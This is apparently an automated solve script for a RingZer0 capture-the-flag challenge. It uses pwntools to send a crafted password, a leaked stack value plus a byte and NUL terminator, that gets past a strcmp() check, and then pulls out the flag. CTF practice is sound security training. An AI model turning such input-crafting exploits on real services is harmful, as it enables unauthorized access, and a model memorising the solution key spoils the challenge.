#!/usr/bin/env python3
from pwn import remote, context
import os
import re
import sys
import time

context.log_level = "error"
HOST = "challenges.ringzer0ctf.com"
PORT = 10109
# The stack qword leak gives `PassC0d3`; the unsafe input buffer requires the
# following byte and a NUL terminator to make strcmp() stop on the intended value.
PASSWORD = b"PassC0d3\x87\x00\n"


def main() -> int:
    nonce = os.environ.get("VERIFY_NONCE", "manual-nonce")
    last_error = ""
    for _ in range(8):
        try:
            r = remote(HOST, PORT, timeout=10)
            banner = r.recvuntil(b"Password:", timeout=5)
            r.send(PASSWORD)
            data = banner + r.recvrepeat(timeout=3)
            r.close()
            break
        except Exception as e:
            last_error = repr(e)
            try:
                r.close()
            except Exception:
                pass
            time.sleep(1)
    else:
        print(f"NONCE:{nonce}")
        print(f"ERROR:{last_error}")
        return 1
    text = data.replace(b"\x00", b"").decode("latin1", "replace").replace("\r", "")
    print(f"NONCE:{nonce}")
    print(text)
    m = re.search(r"FLAG-[A-Za-z0-9_{}\\-]+", text)
    if m:
        print(f"FLAG:{m.group(0)}")
        return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())
